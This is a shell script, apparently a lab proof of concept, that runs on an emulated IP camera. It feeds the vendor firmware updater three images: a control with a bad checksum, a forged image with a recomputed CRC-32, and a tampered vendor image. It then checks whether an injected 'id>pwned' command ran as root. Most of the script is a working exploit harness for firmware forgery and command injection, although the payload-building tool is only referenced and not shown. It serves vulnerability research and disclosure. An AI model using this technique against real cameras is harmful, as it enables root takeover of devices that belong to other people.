#!/camera_bin/bin/busybox ash
# B06-04 guest-side PoC. Started by /lab-init, runs as root next to the vendor init in the emulated
# device and logs to the virtio-serial port (host file guest.log). No vendor file is modified.
# Lab-only additions: (1) this script, (2) /lab/shim/<tool> - logging wrappers that record the argv
# with which libfwupgrade.so's system() calls invoke the flash tools and then exec the vendor tool.
# The PoC only invokes the vendor CLI updater /camera_bin/bin/fwupgrade, which calls
# lib/libfwupgrade.so:fw_upgrade - the same function adminmngr runs after the web upload.
B=/camera_bin/bin/busybox
export PATH=/lab/shim:/usr/bin:/usr/sbin:/bin:/sbin:/gm/bin:/gm/tools:/camera_bin/bin:/camera_bin/sbin
n=0
while [ $n -lt 40 ] && [ ! -c /dev/vport0p1 ]; do $B sleep 1; n=$((n+1)); done
LOG=/dev/vport0p1
[ -c $LOG ] || LOG=/dev/console
exec >$LOG 2>&1
echo "=== B06-04 guest PoC transcript (channel: $LOG, waited ${n}s for the virtio port) ==="
$B date
$B uname -a
n=0
while [ $n -lt 60 ]; do
  if $B ps | $B grep -q '[a]dminmngr' && $B ps | $B grep -q '[m]ini_httpd'; then break; fi
  $B sleep 2
  n=$((n+1))
done
echo "waited $((n*2))s for adminmngr + mini_httpd"
$B ps | $B grep -e 'adminmngr\|mini_httpd\|fwupgrade\|bootinit\|squashfs_init\|poc.sh\|telnetd'
echo "--- vendor binaries exercised (unmodified; sha256 of the initramfs copies is listed in initramfs.inputs.sha256) ---"
$B ls -l /camera_bin/bin/fwupgrade /lib/libfwupgrade.so
echo "--- context ---"
$B id
MP=$($B ps | $B grep '[m]ini_httpd' | $B awk '{print $1}')
echo -n "mini_httpd argv: "; $B tr '\0' ' ' < /proc/$MP/cmdline; echo
echo -n "mini_httpd cwd: "; $B readlink /proc/$MP/cmdline >/dev/null 2>&1; $B readlink /proc/$MP/cwd
$B ls -la /web/html/cgi-bin/upgradeFirmware.cgi /web/html/cgi-bin/upgradeZM.cgi 2>&1
$B ls -la /web/html/ 2>&1 | $B grep -i 'ht\|cgi' 
cd /tmp
$B rm -f /tmp/pwned /tmp/system_calls.log
echo -n "/tmp/pwned before the PoC: "; $B ls /tmp/pwned 2>&1
echo -n "/dev/mtd1: "; $B ls /dev/mtd1 2>&1
echo "READY"
$B sleep 30

echo
echo "=== [1] control: same forged image, one payload byte changed AFTER the CRC-32 was computed ==="
$B cp /lab/poc_badcrc.img /tmp/poc_badcrc.img
echo "poc_badcrc.img: sha256 3cd7f93505b13b5e7a8760c2af325b864aae371cfbec09c6f7692f281dac3058 (host, see initramfs.inputs.sha256)"
echo '$ fwupgrade /tmp/poc_badcrc.img'
/camera_bin/bin/fwupgrade /tmp/poc_badcrc.img 2>/tmp/fw.err
rc=$?
echo "[fwupgrade exit=$rc]  --- stderr of fwupgrade and its system() children: ---"
$B cat /tmp/fw.err
echo -n "/tmp/pwned: "; $B ls /tmp/pwned 2>&1
echo -n "flash tools invoked via system(): "; $B cat /tmp/system_calls.log 2>&1

echo
echo "=== [2] attacker-built 2153-byte image (make_poc.py forge), no vendor material, CRC-32 re-computed ==="
$B cp /lab/poc_fw.img /tmp/poc_fw.img
echo "poc_fw.img: sha256 a7e2051110bbbadf407b1fe74554a555d4ac97cd19e55eeca8bc8b54ed0e9f95 (host, see initramfs.inputs.sha256)"
echo '$ fwupgrade /tmp/poc_fw.img'
/camera_bin/bin/fwupgrade /tmp/poc_fw.img 2>/tmp/fw.err
rc=$?
echo "[fwupgrade exit=$rc]  --- stderr of fwupgrade and its system() children: ---"
$B cat /tmp/fw.err
echo -n "/tmp/poc_fw.img (unlinked by fw_upgrade): "; $B ls /tmp/poc_fw.img 2>&1
echo "--- flash tools invoked through system() by deal_extraction_file (logged by the /lab/shim wrappers) ---"
$B cat /tmp/system_calls.log 2>&1
echo "--- /tmp/pwned, written by the injected 'id>pwned' (runs as root) ---"
$B ls -l /tmp/pwned 2>&1
$B cat /tmp/pwned

echo
echo "=== [3] vendor image with 1 kernel payload byte + kernel sub-image filename changed (make_poc.py tamper), CRC-32 re-computed ==="
$B cp /lab/vendor_tampered.img /tmp/vendor_tampered.img
echo "vendor_tampered.img: sha256 bc70a85d9d84cdd28147606bb36094d74e35b0a7abd1ab0fd5b045d6dacf5cb9 (host)"
$B rm -f /tmp/pwned /tmp/system_calls.log
echo '$ fwupgrade /tmp/vendor_tampered.img'
/camera_bin/bin/fwupgrade /tmp/vendor_tampered.img 2>/tmp/fw.err
rc=$?
echo "[fwupgrade exit=$rc]  --- stderr of fwupgrade and its system() children: ---"
$B cat /tmp/fw.err
echo "--- flash tools invoked through system() ---"
$B cat /tmp/system_calls.log 2>&1
echo "--- /tmp/pwned ---"
$B ls -l /tmp/pwned 2>&1
$B cat /tmp/pwned
echo
echo "--- ps after the PoC ---"
$B ps | $B grep -e 'adminmngr\|mini_httpd\|fwupgrade\|poc.sh'
echo "=== END B06-04 guest PoC transcript ==="
